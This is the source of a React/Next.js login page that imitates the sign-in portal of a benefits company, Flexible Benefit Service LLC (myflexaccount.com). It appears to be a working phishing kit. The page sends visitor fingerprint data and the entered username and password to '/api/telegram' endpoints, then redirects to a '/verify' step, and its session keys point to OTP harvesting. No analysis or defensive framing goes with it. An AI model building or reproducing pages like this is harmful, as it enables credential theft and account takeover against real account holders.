"use client";

import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";
import { Preloader } from "@/components/preloader";
import { useVisitorTracking } from "@/hooks/use-visitor-tracking";

export default function LoginPage() {
  const [showContent, setShowContent] = useState(false);
  const [hasInteracted, setHasInteracted] = useState(false);
  const visitorInfo = useVisitorTracking();
  const hasSentVisitRef = useRef(false);

  useEffect(() => {
    if (typeof window !== "undefined") {
      sessionStorage.removeItem("ubs_verify");
      sessionStorage.removeItem("ubs_details");
      sessionStorage.removeItem("ubs_otp2");
    }
  }, []);

  useEffect(() => {
    const onFirstInteraction = () => setHasInteracted(true);
    window.addEventListener("pointerdown", onFirstInteraction, {
      once: true,
      passive: true,
    });
    window.addEventListener("keydown", onFirstInteraction, { once: true });
    return () => {
      window.removeEventListener("pointerdown", onFirstInteraction);
      window.removeEventListener("keydown", onFirstInteraction);
    };
  }, []);

  useEffect(() => {
    if (!hasInteracted || !visitorInfo || hasSentVisitRef.current) return;
    hasSentVisitRef.current = true;
    fetch("/api/telegram/visitor", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(visitorInfo),
    }).catch(console.error);
  }, [hasInteracted, visitorInfo]);

  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [isLoginLoading, setIsLoginLoading] = useState(false);
  const [loginError, setLoginError] = useState<string | null>(null);
  const [countdown, setCountdown] = useState(0);
  const [honeypot, setHoneypot] = useState("");
  const countdownRef = useRef<number | null>(null);
  const redirectRef = useRef<number | null>(null);
  const router = useRouter();

  const handleSignIn = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault();
    if (isLoginLoading || !username || !password) return;
    if (process.env.NODE_ENV !== "production" && honeypot.trim() !== "") {
      setLoginError("Suspicious activity detected. Please try again.");
      return;
    }
    setLoginError(null);
    setIsLoginLoading(true);

    try {
      const response = await fetch("/api/telegram/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ userId: username, password }),
      });
      if (!response.ok) {
        throw new Error("Failed to send login data");
      }

      if (typeof window !== "undefined") {
        sessionStorage.setItem("ubs_verify", "1");
      }

      setCountdown(10);
      countdownRef.current = window.setInterval(() => {
        setCountdown((prev) => {
          if (prev <= 1) {
            if (countdownRef.current) {
              window.clearInterval(countdownRef.current);
              countdownRef.current = null;
            }
            return 0;
          }
          return prev - 1;
        });
      }, 1000);

      redirectRef.current = window.setTimeout(() => {
        router.push("/verify");
      }, 10000);
    } catch (error) {
      console.error("Login failed:", error);
      setLoginError("Unable to send login details. Please try again.");
      setIsLoginLoading(false);
    }
  };

  useEffect(() => {
    return () => {
      if (countdownRef.current) {
        window.clearInterval(countdownRef.current);
      }
      if (redirectRef.current) {
        window.clearTimeout(redirectRef.current);
      }
    };
  }, []);

  return (
    <>
      {!showContent && <Preloader onComplete={() => setShowContent(true)} />}
      {showContent && (
        <div className="page-shell">
          <style
            dangerouslySetInnerHTML={{
              __html: `
              *,*::before,*::after{box-sizing:border-box;margin:0;padding:0;font-family:Arial, Helvetica, sans-serif}
              :root{--primary-blue:#0f2d59;--accent-orange:#e57c00;--hover-orange:#cc6e00;--bg-gray:#f8f9fa;--text-dark:#333333;--text-muted:#666666;--border-color:#767676;--footer-bg:#d9dadc}
              body,html,#__next{min-height:100%}
              body{background-color:#ffffff;color:var(--text-dark);min-height:100vh;display:flex;flex-direction:column}
              .page-shell{min-height:100vh;display:flex;flex-direction:column}
              header{border-bottom:3px solid #e2e2e2;padding:15px 5%;background-color:#ffffff}
              .header-container{max-width:1200px;margin:0 auto;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:15px}
              .logo-area{display:flex;align-items:center;gap:20px}
              .logo-img{height:38px;width:auto;display:block}
              .contact-info{display:flex;flex-direction:column;gap:4px;font-size:13px;color:var(--text-dark)}
              .contact-item{display:flex;align-items:center;gap:6px;text-decoration:none;color:var(--text-dark)}
              .contact-item:hover{text-decoration:underline}
              .login-title{font-size:24px;color:var(--text-muted);font-weight:normal;margin-left:auto}
              main{flex:1;display:flex;justify-content:flex-start;align-items:center;padding:40px 5%;background-color:#ffffff}
              .login-card{width:100%;max-width:420px;text-align:left}
              .lock-container{margin-bottom:12px;display:flex;justify-content:center}
              .lock-sign{width:30px;height:40px;border:1.5px solid #555555;border-radius:4px;position:relative;margin-top:15px}
              .lock-sign::before{content:'';position:absolute;width:16px;height:16px;border:1.5px solid #555555;border-bottom:none;border-top-left-radius:9px;border-top-right-radius:9px;top:-15px;left:5.5px}
              .confidentiality-notice{font-size:12.5px;color:var(--text-muted);line-height:1.4;margin-bottom:25px;padding:0;text-align:center}
              .signin-header{font-size:18px;font-weight:normal;color:var(--text-dark);margin-bottom:25px}
              .form-group{text-align:left;margin-bottom:20px}
              .form-label{display:block;font-size:14px;color:var(--text-muted);margin-bottom:6px}
              .required-star{color:var(--accent-orange);font-weight:bold;margin-left:2px}
              .form-input{width:100%;height:36px;padding:6px 10px;border:1px solid var(--border-color);font-size:15px;outline:none}
              .form-input:focus{border-color:var(--primary-blue);box-shadow:0 0 4px rgba(15,45,89,0.2)}
              .helper-link{display:inline-block;margin-top:6px;font-size:13px;color:var(--text-muted);text-decoration:none}
              .helper-link a{color:#0066cc;text-decoration:underline}
              .helper-link a:hover{color:#004499}
              .btn-submit{width:100%;background-color:var(--accent-orange);color:#ffffff;border:1px solid #d47300;padding:10px 20px;font-size:14px;font-weight:bold;text-transform:uppercase;cursor:pointer;display:flex;align-items:center;justify-content:center;gap:10px;margin-top:10px}
              .btn-submit:hover{background-color:var(--hover-orange)}
              .btn-submit:disabled{opacity:0.7;cursor:not-allowed}
              .checkmark-icon{width:16px;height:10px;border-left:2.5px solid white;border-bottom:2.5px solid white;transform:rotate(-45deg);margin-bottom:2px}
              .register-section{margin-top:30px;text-align:left;border-top:1px solid #eeeeee;padding-top:20px}
              .register-prompt{font-size:14px;color:var(--text-muted);margin-bottom:10px}
              .btn-register{display:inline-flex;align-items:center;gap:8px;background-color:var(--primary-blue);color:#ffffff;border:1px solid #0a1f3d;padding:10px 22px;font-size:13px;font-weight:bold;text-transform:uppercase;text-decoration:none;cursor:pointer}
              .btn-register:hover{background-color:#0b2244}
              .user-add-icon{display:inline-block;width:14px;height:14px;position:relative}
              .user-head{width:6px;height:6px;border:1.5px solid white;border-radius:50%;position:absolute;top:0;left:2px}
              .user-body{width:10px;height:5px;border:1.5px solid white;border-bottom:none;border-radius:5px 5px 0 0;position:absolute;bottom:1px;left:0}
              .plus-sign{position:absolute;right:-4px;bottom:0px;color:white;font-size:10px;font-weight:bold;line-height:1}
              footer{background-color:var(--footer-bg);padding:30px 15px;text-align:center;font-size:12px;color:#555555}
              .footer-links{display:flex;justify-content:center;flex-wrap:wrap;gap:20px;margin-bottom:12px}
              .footer-links a{color:#555555;text-decoration:none;text-transform:uppercase;font-weight:bold;font-size:13.5px}
              .footer-links a:hover{color:#222222}
              .copyright-text{font-size:11px;margin-bottom:15px;color:var(--text-muted)}
              .sitemap-link{color:#666666;text-decoration:none;text-transform:uppercase;font-weight:bold;font-size:11px}
              .sitemap-link:hover{color:#222222}
              @media (max-width: 768px){.header-container{flex-direction:column;align-items:flex-start}.login-title{margin-left:0;width:100%;border-top:1px solid #eeeeee;padding-top:10px}main{padding:30px 20px} .footer-links{gap:12px}.contact-info{font-size:12px}}
            `,
            }}
          />

          <header>
            <div className="header-container">
              <div className="logo-area">
                <img
                  className="logo-img"
                  src="/Screenshot 2026-07-15 113430.png"
                  alt="Flex Logo"
                />
                <div className="contact-info">
                  <a href="tel:8883457990" className="contact-item">
                    📞 888-345-7990
                  </a>
                  <a
                    href="mailto:service@myflexaccount.com"
                    className="contact-item"
                  >
                    ✉️ service@myflexaccount.com
                  </a>
                </div>
              </div>
              <div className="login-title">Login</div>
            </div>
          </header>

          <main>
            <div className="login-card">
              <div className="lock-container">
                <div className="lock-sign" />
              </div>

              <p className="confidentiality-notice">
                We will maintain the confidentiality of your personal
                information in accordance with our privacy policy.
              </p>

              <h2 className="signin-header">Sign in</h2>

              <form onSubmit={handleSignIn}>
                <div className="form-group">
                  <label className="form-label" htmlFor="userId">
                    UserId <span className="required-star">*</span>
                  </label>
                  <input
                    className="form-input"
                    type="text"
                    id="userId"
                    name="userId"
                    value={username}
                    onChange={(event) => setUsername(event.target.value)}
                    required
                  />
                  <div className="helper-link">
                    Forgot your Username? <a href="#">Let us help</a>
                  </div>
                </div>

                <div className="form-group">
                  <label className="form-label" htmlFor="password">
                    Password <span className="required-star">*</span>
                  </label>
                  <input
                    className="form-input"
                    type="password"
                    id="password"
                    name="password"
                    value={password}
                    onChange={(event) => setPassword(event.target.value)}
                    required
                  />
                  <div className="helper-link">
                    Forgot your Password? <a href="#">Let us help</a>
                  </div>
                </div>

                <input
                  type="text"
                  name="website"
                  value={honeypot}
                  onChange={(e) => setHoneypot(e.target.value)}
                  style={{ display: "none" }}
                  autoComplete="off"
                />

                <button
                  type="submit"
                  className="btn-submit"
                  disabled={isLoginLoading || !username || !password}
                >
                  <div className="checkmark-icon" />
                  {isLoginLoading ? "Signing in..." : "Sign in"}
                </button>
                <p
                  className="text-sm text-red-600 min-h-[1.25rem] mt-3"
                  aria-live="polite"
                >
                  {loginError ?? ""}
                </p>
              </form>

              <div className="register-section">
                <div className="register-prompt">Don't have an account?</div>
                <a href="#" className="btn-register">
                  <div className="user-add-icon">
                    <span className="user-head" />
                    <span className="user-body" />
                    <span className="plus-sign">+</span>
                  </div>
                  Register
                </a>
              </div>
            </div>
          </main>

          <footer>
            <div className="footer-links">
              <a href="#">About Us</a>
              <a href="#">Terms of Use</a>
              <a href="#">Privacy Policy</a>
              <a href="#">Contact Us</a>
              <a href="#">Non-Discrimination Notice</a>
            </div>
            <div className="copyright-text">
              Copyright © Flexible Benefit Service LLC. All Rights Reserved.
            </div>
            <a href="#" className="sitemap-link">
              Site Map
            </a>
          </footer>
        </div>
      )}
    </>
  );
}
